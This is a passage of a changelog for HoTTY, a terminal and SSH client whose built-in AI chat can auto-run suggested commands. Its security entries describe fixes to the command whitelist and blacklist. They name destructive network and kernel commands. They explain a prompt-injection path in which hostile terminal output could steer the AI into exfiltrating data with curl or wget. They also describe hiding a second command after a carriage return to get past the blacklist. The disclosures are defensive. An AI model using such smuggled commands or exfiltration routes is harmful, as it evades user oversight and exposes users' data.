- **AI auto-execute no longer fast-tracks network/kernel *write* commands.** Tools that are safe to query but can also reconfigure the machine — `ip`, `ifconfig`, `route`, `arp`, `netsh`, `sysctl` and `dmesg` — stay on the auto-execute Whitelist only for their read-only forms. Their write subcommands (for example `ip route del`, `ifconfig eth0 down`, `route add`/`del`, `arp -d`/`-s`, `netsh set`/`add`/`delete`/`reset`, `sysctl -w`, `dmesg -c`/`--clear`) are no longer auto-run and now wait for your confirmation.
- **A hidden second command after a carriage return can't slip past the Blacklist.** The Blacklist check now treats a bare carriage return as a command boundary — the same as the Whitelist and the terminal itself — so a blacklisted command tucked after a `\r` is caught instead of being shielded by a benign first token.
- **Linking a terminal to a chat now asks for data-sharing consent** the first time, the same as turning on Watch — because linking a live terminal streams its output to your AI provider. (Unlinking sends nothing and is never gated.)
- **The SFTP server is hardened against misbehaving clients.** A single read request is now capped at 256 KiB (matching OpenSSH), so a client can no longer force a multi-gigabyte memory allocation with one oversized request, and a connection that stalls mid-handshake is dropped after 30 seconds instead of lingering — including when you stop the server.

## v2.0.10-beta4

This beta follows up on beta3's terminal-width fix for network devices that lock their terminal width at login (such as Huawei USG / VRP). Beta3's fix turned out to be incomplete — the size sent at connect was still the 80×24 fallback — so this release both fixes that and adds a **Fixed terminal size** option that keeps the terminal pinned to the width the device actually agreed to.

### New Features

- **Fixed terminal size — keep the terminal pinned to the width negotiated at connect.** Devices such as Huawei USG / VRP lock their terminal width at login and ignore every later resize, so resizing the HoTTY window made what you see drift out of sync with how the device wraps and edits your command line. The new option pins the terminal grid to the connect-time width instead of reflowing it. Set the default in **Settings → General → Terminal → Fixed terminal size**: *Auto* (the new default) pins only devices HoTTY recognises from the SSH identification, or force it *On* / *Off* for every connection. You can override it per connection in the connection form and in the host tree, or flip it for the current tab from the tab's right-click menu. A pinned terminal tints the unused space beside the grid when the pane is wider than the terminal, and scrolls horizontally when the pane is narrower — the view follows the cursor as you type. The tint is a new themeable colour you can adjust in the custom theme editor.

### Bug Fixes

- **The terminal size sent at connect is now really your window size.** v2.0.10-beta3 changed HoTTY to size the initial SSH terminal to your actual window, but the terminal itself was only created *after* the session finished connecting — so it had no measured width to report yet, and the connection still requested the 80×24 fallback. That left the original cursor-jumping problem in place on devices that latch the width. The terminal is now created underneath the connecting overlay, measures its real width, and reports it before the remote terminal is allocated.

## v2.0.10-beta3

This beta fixes a terminal-compatibility issue with network devices that lock their terminal width at login (such as Huawei USG / VRP): editing a command recalled from history no longer sends the cursor jumping to the line above.

### Bug Fixes

- **Editing a recalled long command no longer jumps the cursor to the previous line on devices that fix their terminal width at login (e.g. Huawei USG / VRP).** HoTTY always requested an 80×24 SSH terminal at connect and only sent your real window size afterward — but these devices ignore that later resize, so they wrapped and edited the command line at 80 columns while HoTTY displayed it wider, throwing Backspace off across the wrap boundary. HoTTY now sizes the initial SSH terminal to your actual window, so the device wraps and edits at the same width you see.

## v2.0.10-beta2

This beta is a robustness and safety pass over AI Chat. **Stop** now reliably interrupts a streaming reply, the model list no longer gets stuck on an error right after sign-in, sign-in and sign-out behave correctly across providers, and only one AI Chat pane ever opens. It also tightens command auto-execution: network and kernel tools that can reconfigure the machine no longer auto-run their write subcommands.

### Improvements

- **Friendlier AI errors.** When a request to your AI provider fails, the chat now shows a short, plain message — *"An error occurred while communicating with <provider>. Please try again."* — instead of a raw technical error. The technical detail is written to the debug log for troubleshooting.

### Bug Fixes

- **Stop now reliably interrupts a streaming AI reply.** Pressing **Stop** while a response was streaming — and HoTTY's own stream watchdog — could get queued behind the very reply it was trying to cancel, so the reply kept going. Cancellation now runs independently of the stream and takes effect immediately; starting a new message also cancels a still-streaming previous one.
- **The AI model list no longer gets stuck on "Failed to retrieve the AI model list."** Right after sign-in — before the network is back up on resume, or while your access token is still refreshing — the one-shot model fetch could fail and pin that error until you restarted HoTTY. HoTTY now refreshes an expired sign-in token before listing models and retries the fetch a few times with a short backoff before showing the error.
- **Sign-in and sign-out now behave correctly across providers.** **Logout** now disconnects *every* AI provider rather than only the one currently selected (which previously left other providers' stored credentials to silently re-authenticate when you switched to them); signing out one provider no longer blocks HoTTY from automatically re-signing-in a *different*, still-authenticated provider; and a failed sign-in attempt while you are already signed in shows the error without wrongly flipping you to signed-out.
- **Only one AI Chat pane opens, and closing it cleans up fully.** Choosing **AI Chat** from the Features menu now focuses the existing pane instead of opening a second one — two panes previously fought over terminal-watch capture. Closing the pane now stops everything it was watching and frees each tab's conversation history, so a watch can't linger or be resurrected after the pane is gone.
- **Disconnecting a watched terminal no longer clears a still-open chat tab.** When several AI Chat tabs were linked to the same terminal and it disconnected, an out-of-date snapshot could close and wipe the history of a tab that should have survived. The surviving tab now keeps its conversation and re-links automatically when the terminal reconnects.
- **Changing the watch buffer size now applies to sessions you're already watching**, not just ones you link afterward.
- **Internal notes to the AI are no longer lost when they arrive together.** Terminal output, "not connected" notes and decline notes that HoTTY sends to the AI on your behalf are now queued, so several arriving while a reply is still streaming can no longer overwrite each other — every one reaches the model.
- **The AI Chat pane's background updates immediately** when you change the terminal background or theme, instead of waiting for the next unrelated refresh.

### Security

- **AI auto-execute no longer fast-tracks network/kernel *write* commands.** Tools that are safe to query but can also reconfigure the machine — `ip`, `ifconfig`, `route`, `arp`, `netsh`, `sysctl` and `dmesg` — stay on the auto-execute Whitelist only for their read-only forms. Their write subcommands (for example `ip route del`, `ifconfig eth0 down`, `route add`/`del`, `arp -d`/`-s`, `netsh set`/`add`/`delete`/`reset`, `sysctl -w`, `dmesg -c`/`--clear`) are no longer auto-run and now wait for your confirmation.
- **A hidden second command after a carriage return can't slip past the Blacklist.** The Blacklist check now treats a bare carriage return as a command boundary — the same as the Whitelist and the terminal itself — so a blacklisted command tucked after a `\r` is caught instead of being shielded by a benign first token.
- **Linking a terminal to a chat now asks for data-sharing consent** the first time, the same as turning on Watch — because linking a live terminal streams its output to your AI provider. (Unlinking sends nothing and is never gated.)

## v2.0.10-beta1

This beta adds a **Don't Execute** button so you can decline an AI-suggested command in one click — the AI is told and can offer a different approach — and fixes a set of AI Chat issues: each chat tab now keeps its own conversation, the *"select a model"* hint no longer flashes while models are loading, and stopping a response no longer leaves HoTTY's internal text in the message box.

### New Features

- **Decline an AI-suggested command with "Don't Execute".** When the AI suggests a command and it's waiting for your confirmation, a new **Don't Execute** button sits next to **Run in Terminal**. Click it to decline the command — the block is marked **Declined** and the AI is told, so instead of the suggestion just hanging there, it acknowledges your choice and can propose a different approach. Declining one command doesn't affect any others.

### Bug Fixes

- **Each AI Chat tab now keeps its own conversation.** Previously every tab in an AI Chat pane shared a single underlying conversation, so a newly opened tab could inherit — and be steered by — an earlier tab's exchanges. Each tab now has its own isolated context: a new tab starts clean, closing a tab frees its history, and switching AI provider clears every tab.
- **The "select a model" hint no longer flashes on startup.** The *"Select a model in the header to send messages"* hint no longer appears for a moment while the model list is still loading (your previously-used model auto-selects a beat later), and it stays hidden when the model list can't be loaded. It now shows only once models are available but none is selected.
- **Stopping an AI response no longer drops internal text into the message box.** When you press **Stop** during a reply, only a message *you* typed is restored to the input box for editing and resending. The terminal output and internal notes HoTTY sends to the AI on your behalf are no longer dumped into the prompt, and anything you were typing while the response streamed is left untouched.

## v2.0.9

The v2.0.9 stable release, consolidating the v2.0.9 beta series. The headline change is a reworked **AI sign-in**: credentials for every provider now live in **Settings → AI**, your signed-in state is shared across all open windows and remembered between launches, and the in-app AI setup help is expanded with step-by-step instructions and troubleshooting. This release also makes the **New Connection** form remember what you typed after connecting, and gives clearer, plain-language messages when a connection can't be started.

### Improvements

- **AI sign-in has moved to Settings → AI.** You now enter your credentials for every provider — Gemini, Vertex AI, OpenAI and Anthropic — in **Settings → AI**, directly below the provider selector, alongside your authentication status and a **Logout** button. The AI Chat pane no longer has any credential fields; while you are not signed in it shows a **Not signed in** message with an **Open Settings** button that jumps straight to the AI tab.
- **Your AI sign-in is now shared across windows and remembered between launches.** Signing in — or out — in one window is reflected in every open window, and HoTTY re-authenticates automatically the next time you start it, so you only sign in once. OpenAI and Anthropic API keys are now kept (encrypted with Windows DPAPI) for this automatic re-sign-in as well.
- **Clearer AI setup help.** The in-app Help walks you through creating credentials for each provider step by step — including the easily-missed **Test users** step on Google's OAuth consent screen — and adds an **"If sign-in fails"** troubleshooting section covering the most common sign-in errors.
- **The New Connection form now keeps your entries after connecting.** When you connect from a manually-entered **New Connection** (no saved host selected), the dialog keeps the values you typed — host, port, username and the rest — so the next time you open it, it's already pre-filled for a similar host. Connecting to a saved host or a GCP instance still clears the form as before, so a saved host's decrypted password is never left in the fields.
- **Friendlier connection errors.** When a connection can't be started, HoTTY now shows a plain-language reason instead of the raw Windows system message — for serial ports (*"Serial port COM3 is in use or access was denied"* / *"…not found"*), and now also for local shell, WSL and GCP IAP sessions (for example *"wsl.exe not found — check that it is installed and the path is correct"*).
- **Text Editor and File Explorer panes are off by default on new installs.** A fresh install now starts with the Text Editor and File Explorer panes disabled in the Features menu; turn either on any time in **Settings → Features**. Existing installs keep the panes you already had enabled.

### Bug Fixes

- **New Connection no longer shows Telnet paired with the wrong default port.** When the form was cleared back to a fresh **New Connection** — for example after connecting a saved Telnet host, or clicking **New Connection** while a Telnet host was selected — the protocol stayed on **Telnet** while the port was reset to **22** (SSH's default), leaving an inconsistent *Telnet + port 22*. The form now resets protocol and port together, so a fresh New Connection always starts as **SSH on port 22**.
- **You're now told when an accepted SSH host key can't be saved.** If HoTTY accepted a new SSH host key but then failed to write it to `known_hosts`, it previously failed silently — so you would be asked to confirm the same host again on your next connection with no explanation. It now shows a notification when this happens.

## v2.0.9-beta3

This beta fixes a **New Connection** form glitch introduced by the beta2 entry-retention change, where the protocol and port could fall out of sync.

### Bug Fixes

- **New Connection no longer shows Telnet paired with the wrong default port.** When the form was cleared back to a fresh **New Connection** — for example after connecting a saved Telnet host, or clicking **New Connection** while a Telnet host was selected — the protocol stayed on **Telnet** while the port was reset to **22** (SSH's default), leaving an inconsistent *Telnet + port 22*. The form now resets protocol and port together, so a fresh New Connection always starts as **SSH on port 22**.

## v2.0.9-beta2

This beta makes the **New Connection** form remember what you typed after you connect, so reopening the dialog is pre-filled for your next similar host.

### Improvements

- **The New Connection form now keeps your entries after connecting.** When you connect from a manually-entered **New Connection** (no saved host selected), the dialog keeps the values you typed — host, port, username and the rest — so the next time you open it, it's already pre-filled for a similar host. Connecting to a saved host or a GCP instance still clears the form as before, so a saved host's decrypted password is never left in the fields.

## v2.0.9-beta1

This beta reworks **AI sign-in**: credentials for every provider now live in **Settings → AI** instead of the AI Chat pane, your signed-in state is shared across all open windows and remembered between launches, and the in-app AI setup help has been expanded with step-by-step instructions and troubleshooting. It also makes serial-port connection failures easier to read.

### Improvements

- **AI sign-in has moved to Settings → AI.** You now enter your credentials for every provider — Gemini, Vertex AI, OpenAI and Anthropic — in **Settings → AI**, directly below the provider selector, alongside your authentication status and a **Logout** button. The AI Chat pane no longer has any credential fields; while you are not signed in it shows a **Not signed in** message with an **Open Settings** button that jumps straight to the AI tab.
- **Your AI sign-in is now shared across windows and remembered between launches.** Signing in — or out — in one window is reflected in every open window, and HoTTY re-authenticates automatically the next time you start it, so you only sign in once. OpenAI and Anthropic API keys are now kept (encrypted with Windows DPAPI) for this automatic re-sign-in as well.
- **Clearer AI setup help.** The in-app Help walks you through creating credentials for each provider step by step — including the easily-missed **Test users** step on Google's OAuth consent screen — and adds an **"If sign-in fails"** troubleshooting section covering the most common sign-in errors.
- **Friendlier serial-port connection errors.** When a COM port can't be opened, HoTTY now shows a plain-language reason — for example *"Serial port COM3 is in use or access was denied"* or *"…not found"* — instead of the raw Windows system message.

## v2.0.8

The v2.0.8 stable release, consolidating the v2.0.8 beta series. The headline additions are **multi-window support**, a redesigned free-form **"Ask AI"** on terminal selections, and a round of **Web Browser** enhancements (page zoom, persistent logins, clear-browsing-data, Open All, and folder sorting) — together with a broad **security and stability hardening** pass across AI auto-execution, SSH host-key handling, and multi-window session isolation.

### Breaking Changes

- **Customizable "Ask AI Commands" have been removed.** The preset right-click commands (such as "What is this?" and "Fix this") and the **Settings → AI → Ask AI Commands** editor are gone, replaced by the free-form inline **Ask AI** box (below). Any custom Ask AI commands you configured will no longer appear.

### New Features

- **Open multiple windows in one process.** Open a new HoTTY window from the sidebar's **New Window** button or **Ctrl + Shift + N** — and launching HoTTY again now opens another window in the existing process instead of a separate copy. Each window keeps its own pane layout and terminal sessions, while your settings, theme, host tree and bookmarks stay shared and in sync across every open window. Closing a window cleans up only that window's sessions.
- **Link an AI Chat to a terminal in another window.** The AI Chat pane's link picker lists terminals from every open window, grouped by window, so a chat in one window can watch and drive a session running in another.
- **Ask the AI about terminal output with a right-click.** Select text in a terminal, right-click the selection, and type your question in the inline **"Ask AI"** box — **Enter** sends (**Shift + Enter** for a new line). HoTTY opens or focuses the AI Chat pane and sends your question together with the selected text. (Click a Terminal Marker first to select a whole output block.)
- **One-time AI data-sharing notice.** The first time an AI feature would send terminal data to your configured provider, HoTTY shows a brief disclosure of what is sent, when, and how known secrets are redacted — you confirm once before anything is sent. Review it, see your consent status, or reset it any time in **Settings → AI → Data Handling**.
- **Third-Party Licenses viewer.** **Settings → About → Third-Party Licenses** lists the open-source projects bundled with HoTTY together with their license texts.
- **Web Browser — page zoom.** Zoom the current page from the toolbar (also with **Ctrl + mouse wheel** and **Ctrl + +/−/0**), set a default zoom that new panes start at, and make the current zoom the default. Each pane keeps its own zoom for the session.
- **Web Browser — clear browsing data.** From the toolbar's **⋯ More** menu, clear cookies & site data, cached images and files, browsing history, saved passwords and autofill data — you choose what to remove. Clearing cookies signs you out of the sites you visited; your bookmarks and HoTTY's own settings are always kept.
- **Web Browser — Open All in a folder.** Right-click a folder — in the host tree, on the New Session dialog's 🌐 Web tab, or in the Web Browser's bookmarks list — and choose **Open All** to connect to every host, or open every bookmarked site each in its own browser pane (including items in sub-folders). Folders with 5 or more items ask for confirmation first.
- **Web Browser — persistent session logins.** Sites that sign you in with a session cookie (for example the Cisco Meraki dashboard), which WebView2 previously discarded on close, now stay signed in across restarts.
- **Sort folders ascending or descending.** Host-tree folders and web-bookmark folders can now be sorted in either direction from the folder's right-click menu (descending is new).

### Improvements

- **Web Browser toolbar decluttered.** Less-frequent actions — including clear browsing data — now live in a **⋯ More** menu, and the clear-data category choices appear inline in that menu instead of in a separate pop-up dialog.

### Bug Fixes

- **Multi-window stability.** Running an AI command against a terminal owned by another window now works (it previously failed with "[not connected]"); a setting changed in one window syncs live to the others without simultaneous edits clobbering each other; two windows can watch the same terminal for AI without one wiping the other's captured output; and window-targeted actions — the AI "bring window to front", the terminal right-click menu, and the GCP IAP "start VM?" prompt — now act on the window that owns the session instead of the main window.
- **One stuck connection no longer freezes everything.** A single unresponsive SSH/Telnet peer could block typing, resizing and opening or closing across all sessions and windows; each session is now isolated, so only the affected one waits.
- **Idle local and WSL sessions are fully cleaned up on close.** Closing a local shell or WSL session that was sitting idle previously left its underlying process and reader threads running; they are now terminated on disconnect.
- **Web Browser: no more stray view after a fast close.** Closing a Web Browser tab immediately after opening it could leave a native browser view painted over the UI until restart; this race is fixed.
- **Telnet: robust to non-ASCII login banners.** A telnet server that sent a long multi-byte banner before the login prompt could crash the connection's reader; fixed.
- **Host-key and config files are saved crash-safely.** A rare failure while replacing `known_hosts` or a config file can no longer leave it empty or truncated — the previous contents are kept until the new file is safely in place — and accepting a new host key in two windows at the same time no longer risks dropping one of them.

### Security

- **AI auto-execute is harder to slip past.** In *auto-execute-safe* mode: interpreter and "runner" commands that can run arbitrary code or write files (`env`, `awk`, `sed`, `find`, `git`, shells and similar) are no longer fast-tracked by the whitelist; the network tools `curl`, `wget` and `nmap` were removed from the default whitelist (closing a data-exfiltration path); a bare `&` separator is treated as command chaining; whitelist phrases must match from the start of a command; and a carriage return embedded in a command is now treated as a command boundary, so a whitelisted first token can no longer shield a hidden second command after it.
- **Terminal output sent to the AI is redacted for secrets.** Watched terminal output, selected text and auto-execution results now have passwords, API keys, tokens and `Bearer` headers redacted before they are sent to your AI provider.
- **AI Chat links open safely.** A link in an AI response now opens through HoTTY's confirmed external-open path (which shows the full URL for your approval) instead of navigating the app window to it in place — closing a phishing / UI-spoofing vector.
- **An SSH host-key change is no longer downgraded to a "new host" prompt.** If a known host presents a key of a different type than the one on record, HoTTY now shows the "host key changed — possible MITM" warning instead of the milder "new host" prompt.
- **The SSH host-key prompt is no longer cancelled by the connection timeout.** The host-key confirmation (including the "HOST KEY CHANGED" warning) now stays open for your decision even though the network handshake still fails fast.
- **Web Browser session-cookie persistence is scoped to the page you're viewing.** Keeping a site's session login signed in no longer re-stamps every cookie in the shared browser profile (including HoTTY's own) as long-lived — only cookies for the current page are affected.
- **File Server: upload-path symlink escape closed.** The built-in TFTP/SFTP server's write path resolves and rejects a final-component symlink (including a dangling one), so a symlink planted inside the served folder can no longer redirect an upload outside it.

## v2.0.8-beta5

This beta is a broad **stability and security hardening** pass — with fixes across multi-window support, SSH host-key handling, and AI auto-execution — and adds a **page zoom** control to the Web Browser.

### New Features

- **Web Browser page zoom.** The Web Browser toolbar has a new zoom control: zoom the current page in and out (also with **Ctrl + mouse wheel** and **Ctrl + +/−/0**), set a default zoom that new panes start at, and make the current zoom the default. Each pane keeps its own zoom for the session. The toolbar has also been decluttered.

### Bug Fixes

- **Running an AI command against a terminal in another window now works.** With the AI Chat linked to a session owned by a different window, executing a command previously failed with "[not connected]"; cross-window execution now works, as intended for cross-window links.
- **Settings now sync live between windows.** Changing a setting (theme, font size, and so on) in one window updates every other open window immediately, and simultaneous edits to different settings in different windows no longer overwrite each other.
- **One stuck connection no longer freezes everything.** A single unresponsive SSH/Telnet peer could block typing, resizing and opening or closing across all sessions and windows; each session is now isolated, so only the affected one waits.
- **Idle local and WSL sessions are fully cleaned up on close.** Closing a local shell or WSL session that was sitting idle previously left its underlying process and reader threads running; they are now terminated on disconnect.
- **Two windows can watch the same terminal for AI independently.** Watching one session from two windows no longer lets one window wipe or steal the other's captured output; capture stops only when the last watching window stops.
- **Web Browser: no more stray view after a fast close.** Closing a Web Browser tab immediately after opening it could leave a native browser view painted over the UI until restart; this race is fixed.
- **Multi-window: correct window targeting.** In a secondary window, the AI "bring window to front" action and the terminal right-click menu no longer target the main window, and the GCP IAP "start VM?" prompt now appears only in the window that owns the session instead of in every window.
- **Telnet: robust to non-ASCII login banners.** A telnet server that sent a long multi-byte (for example non-ASCII) banner before the login prompt could crash the connection's reader; fixed.
- **Host-key and config files are saved crash-safely.** A rare failure while replacing `known_hosts` or a config file can no longer leave it empty or truncated — the previous contents are kept until the new file is safely in place — and accepting a new host key in two windows at the same time no longer risks dropping one of them.

### Security

- **AI auto-execute no longer fast-tracks interpreter or "runner" commands.** In *auto-execute-safe* mode, commands that can run arbitrary code or have an exec/file-write escape hatch — `env`, `awk`, `sed`, `find`, `git`, shells and similar — are no longer auto-run via the whitelist; they are deferred to the AI's read-only verdict or a manual confirmation. A bare `&` command separator is now treated as command chaining. This closes ways a destructive command could slip through the auto-execute safety check.
- **Terminal output sent to the AI is redacted for secrets.** Watched terminal output, selected text and auto-execution results now have passwords, API keys, tokens and `Bearer` headers redacted before they are sent to your AI provider.
- **An SSH host-key change is no longer downgraded to a "new host" prompt.** If a known host presents a key of a different type than the one on record, HoTTY now shows the "host key changed — possible MITM" warning instead of the milder "new host" prompt, closing a downgrade an attacker could exploit.
- **The SSH host-key prompt is no longer cancelled by the connection timeout.** The host-key confirmation (including the "HOST KEY CHANGED" warning) was previously killed by the short connect timeout (default 5 seconds) before you could read the fingerprint — failing the connection and orphaning the prompt. The network handshake still fails fast, but the prompt now stays open for your decision.
- **Web Browser session-cookie persistence is scoped to the page you're viewing.** Keeping a site's session login signed in no longer re-stamps every cookie in the shared browser profile (including HoTTY's own) as long-lived — only cookies for the current page are affected.

## v2.0.8-beta4

This beta adds an **Open All** command to host and bookmark folders, so you can launch everything in a folder in one action.

### New Features

- **Open every host or bookmark in a folder at once.** Right-click a folder — in the host tree (New Session dialog), on the New Session dialog's 🌐 Web tab, or in the Web Browser's in-page bookmarks list — and choose **Open All**. HoTTY connects to every host in that folder, or opens every bookmarked site each in its own browser pane, including items nested in sub-folders. When a folder holds 5 or more items you're asked to confirm first, so a large batch never opens by accident.

## v2.0.8-beta3

This beta makes the embedded **Web Browser** keep you signed in to more sites across restarts, and adds a **Clear browsing data** dialog so you can wipe cookies, cache, history and saved passwords on demand.

### New Features

- **Clear the Web Browser's browsing data.** A new trash button in the Web Browser toolbar opens a **Clear browsing data** dialog where you choose what to remove — cookies & site data, cached images and files, browsing history, saved passwords, and autofill data — then confirm. Clearing cookies signs you out of the sites you visited. Your bookmarks and HoTTY's own settings are always kept.

### Bug Fixes

- **Web Browser logins that rely on session cookies now survive a restart.** Some sites (for example the Cisco Meraki dashboard) sign you in with a session cookie, which WebView2 discarded when HoTTY closed — so you were signed out on the next launch even though the browser's profile is persistent. HoTTY now preserves these sessions, so those logins are remembered across restarts like other sites.

## v2.0.8-beta2

This beta adds **multi-window support** — open multiple HoTTY windows in a single process, each with its own panes and terminal sessions while sharing your settings, theme, host tree and bookmarks. It also introduces a one-time **AI data-sharing notice** and a **Third-Party Licenses** viewer.

### New Features

- **Open multiple windows in one process.** Open a new HoTTY window from the new **New Window** button in the sidebar or with **Ctrl + Shift + N** — and launching HoTTY again now opens another window in the existing process instead of a separate copy. Each window keeps its own pane layout and terminal sessions, while your settings, theme, host tree and bookmarks stay shared and in sync across every open window. Closing a window cleans up only that window's sessions.
- **Link an AI Chat to a terminal in another window.** The AI Chat pane's link picker now lists terminals from every open window, grouped by window, so a chat in one window can watch and drive a session running in another. Sessions are shared app-wide, so Watch Mode and command execution work across windows.
- **One-time AI data-sharing notice.** The first time an AI feature would send terminal data to your configured provider, HoTTY now shows a brief disclosure of what is sent, when, and how known secrets are redacted — you confirm once before anything is sent. You can review the disclosure, see your consent status, and reset it (**Show again**) any time in **Settings → AI → Data Handling**.
- **Third-Party Licenses viewer.** **Settings → About → Third-Party Licenses** now lists the open-source projects bundled with HoTTY together with their license texts.

## v2.0.8-beta1

This beta redesigns the terminal **"Ask AI"** flow — replacing the customizable Ask AI Commands with a quick, free-form inline question box — and hardens the AI auto-execution and File Server security model.

### Breaking Changes

- **Customizable "Ask AI Commands" have been removed.** The preset right-click commands (such as "What is this?", "Research root cause" and "Fix this") and the **Settings → AI → Ask AI Commands** editor — where you could add, reorder and template your own `{selection}` prompts — are gone, replaced by the free-form inline box below. Any custom Ask AI commands you had configured will no longer appear, and the terminal right-click no longer shows a command list.

### New Features

- **Ask the AI about terminal output with a right-click.** Select text in a terminal, right-click the selection, and type your question in the inline **"Ask AI"** box that appears — press **Enter** to send (**Shift + Enter** for a new line). HoTTY opens or focuses the AI Chat pane and sends your question together with the selected text. (Click a Terminal Marker first to select a whole output block.) This replaces the previous modal-with-preset-commands flow with a faster, free-form question.

### Security

- **AI auto-execution no longer treats network tools as safe.** `curl`, `wget` and `nmap` have been removed from the default auto-execute Whitelist, closing a data-exfiltration path: a plain `GET` could otherwise send terminal or selected data to a remote host without tripping the write-method guard (terminal output from a hostile host is fed to the model, a prompt-injection surface). Whitelist phrase matching is now anchored to the start of a command, so a benign whitelisted phrase can no longer auto-allow an unrelated command that merely contains it.
- **File Server: upload-path symlink escape closed.** The built-in TFTP/SFTP server's write path now resolves and rejects a final-component symlink (including a dangling one), so a symlink planted inside the served folder can no longer redirect an upload outside it.

## v2.0.7

The v2.0.7 stable release, consolidating the v2.0.7 beta series. It brings three major additions — a fully multilingual interface, a built-in **File Server** for pushing firmware to network gear, and an embedded **Web Browser** for device web admin UIs — together with supply-chain hardening of the build pipeline and a round of reliability fixes (serial typing latency, session logging, and SSH host-key handling).

### New Features

- **The HoTTY interface is now available in 8 languages.** A new **Display language** selector in **Settings → General** switches the entire UI — menus, tabs, dialogs, settings, the AI chat panel, and in-app help — between **English, 日本語 (Japanese), 简体中文 (Simplified Chinese), 繁體中文 (Traditional Chinese), 한국어 (Korean), Русский (Russian), Español (Spanish), and Français (French)**. The change applies instantly with no restart, and your choice is remembered across launches. English remains the default, so existing installs are unaffected until you choose another language. (The AI's response language is configured separately in the AI chat panel and is unchanged by this setting.)
- **Built-in File Server (TFTP + SFTP) for firmware uploads.** A new **File Server** pane (tab bar → Features → "File Server") runs an in-app **TFTP** server (UDP, default port 69 — the classic Cisco IOS `copy tftp: flash:` method) and an **SFTP** server (SSH-based, default port 2222, username/password authentication) over a folder you select, so routers, switches and other LAN devices can download or upload firmware/config images directly. Serving is read-only by default (toggle **Allow uploads** per protocol for device→PC transfers); every request is confined to the chosen folder (path traversal, symlink escapes and sensitive system-path access are blocked); the SFTP host key is generated automatically and stored encrypted; and a live transfer log shows each client, file and direction. If **Windows Firewall** is blocking inbound connections, the pane says so and offers a one-click **Allow through firewall** (requires administrator). The server runs only while its tab is open — closing the tab stops it and releases its ports. The feature can be turned off in **Settings → Features**.
- **Embedded Web Browser for device web admin UIs.** Open web pages inside HoTTY in an embedded browser (Microsoft Edge WebView2) — ideal for the web admin UIs of routers, switches, iLO/iDRAC and other network gear, side by side with your terminals. Launch it from the **New Session** dialog's new **🌐 Web** tab, with either a blank tab or a saved bookmark. The pane has Back / Forward / Reload / Stop and an address bar that navigates to a typed URL or **runs a web search** for free text. Organize sites in a **folder tree of bookmarks** — add, rename, delete and drag to reorder — and open a saved bookmark straight from the toolbar's bookmarks button without leaving the browser; the **★** button files the current page into a folder you pick. Login sessions persist across restarts and the browser can **save and autofill passwords**, kept in HoTTY's own encrypted profile (separate from your system Edge/Chrome). The browsed page is sandboxed and cannot reach HoTTY's internals. The whole feature can be turned off in **Settings → Features**.

### Improvements

- **Richer tab right-click menus.** Right-clicking a tab now offers actions tailored to that tab: **Watch with AI** / **Stop AI Watch** on a terminal session, **Save to Host Tree…** on an SSH/Telnet session, and **Add Bookmark…** on a Web Browser tab. When bookmarking a page, the destination folder is chosen with an expandable tree instead of a flat drop-down.

### Bug Fixes

- **Serial connections no longer lag while you type.** On a serial session, the read and write paths shared a single internal lock, so a keystroke could be held up waiting for the current read cycle to finish before being sent — adding up to ~100 ms of latency per character on an idle line. Reading and writing now use independent handles, so what you type is echoed without the stall.
- **Session logging now fails loudly instead of silently truncating.** If writing to a session log file failed mid-session (for example, the disk filled up or the log folder became unavailable), the error was silently ignored and the transcript was quietly cut short. Such a failure is now reported and logging for that session is stopped, so a log file is never left silently incomplete. In the unlikely event of a filename collision that couldn't be resolved, HoTTY now picks a unique name rather than risk overwriting an existing log.
- **Accepting a changed SSH host key is now recorded atomically.** When you accept and remember a host whose key has changed (on a direct or jump-host connection), the old and new entries are written in a single update. Previously there was a brief window in which a second, simultaneous connection to the same host could see the key as missing and prompt you again unnecessarily.
- **Fixed an event-listener leak in the Ping Monitor pane.** Repeatedly opening and closing the Ping Monitor pane could leave stale background event subscriptions behind; they are now always cleaned up when the pane closes.

### Security

- **Dependency supply-chain hardening.** Builds now install strictly from verified lockfiles with cryptographic integrity checking, the public package registries are pinned (guarding against dependency-confusion swaps), and dependency updates are held for a multi-day cooldown before adoption — so a maliciously published version is not pulled in before it is detected and removed. Every release, and every push via CI, is now gated on npm registry-signature verification (`npm audit signatures`) plus a `cargo-deny` audit covering security advisories, crate sources, and licenses.

## v2.0.7-beta7

Quality-of-life refinements to the **Web Browser** added in beta6: a bookmarks button in the toolbar, an address bar that falls back to web search, and richer tab right-click menus — plus a fix for dragging terminal tabs onto a browser pane.

### New Features

- **Open a saved bookmark without leaving the browser.** The Web Browser toolbar has a new bookmarks button that drops down your saved bookmark folder tree — click any entry to navigate there in the current pane (it shows "No bookmarks yet" until you save one). Previously, opening a bookmark meant going back to the **New Session → Web** tab.
- **The address bar now searches the web for non-URL text.** Typing something that isn't a web address — free text or a single bare word — runs a Google search instead of failing to navigate, matching the omnibox behavior of a normal browser. Host-like input (a domain, an IP address, `host:port`, or `localhost`) still navigates directly, and an explicit `http://` / `https://` address is unchanged.

### Improvements

- **Richer tab right-click menus.** Right-clicking a tab now offers actions tailored to that tab: **Watch with AI** / **Stop AI Watch** on a terminal session, **Save to Host Tree…** on an SSH/Telnet session, and **Add Bookmark…** on a Web Browser tab (the same as the toolbar ★). The browser's own right-click menu is also suppressed on tabs, so only HoTTY's menu appears.
- **A folder tree when bookmarking a page.** The Add Bookmark dialog now picks the destination folder with an expandable tree instead of a flat drop-down, making it easier to file a page into a nested folder.

### Bug Fixes

- **Dragging a terminal tab onto a Web Browser pane now works.** The browser's embedded native view sits above the page and was swallowing drag-and-drop events, so dropping a terminal onto a browser pane's grid cell did nothing. The view is now hidden for the duration of a tab drag, so the drop lands on the cell underneath as expected.

## v2.0.7-beta6

A built-in **Web Browser** for opening network-device web admin UIs (and any site) right inside HoTTY — launched from the New Session dialog, with folder-organized bookmarks and saved logins.

### New Features

- **Web Browser pane.** Open web pages inside HoTTY in an embedded browser (Microsoft Edge WebView2) — ideal for the web admin UIs of routers, switches, iLO/iDRAC and other network gear, side by side with your terminals. Launch it from the **New Session** dialog's new **🌐 Web** tab: choose **🆕 New Web Browser** for a blank tab, or double-click a saved bookmark. The pane has Back / Forward / Reload / Stop and an address bar (only `http://` and `https://` are allowed; an address typed without a scheme defaults to `http://`). Login sessions persist across restarts, and the browser can **save and autofill passwords** — kept in HoTTY's own encrypted browser profile, separate from your system Edge/Chrome. The browsed page is sandboxed and cannot reach HoTTY's internals. The whole feature can be turned off in **Settings → Features**.
- **Web bookmarks.** Organize sites in a folder tree under the New Session **Web** tab — add, rename, delete, and drag to reorder — then click a bookmark to open it in a new browser pane. While browsing, the **★** button in the toolbar saves the current page into a folder you choose. Bookmarks are stored locally and contain no credentials.

## v2.0.7-beta5

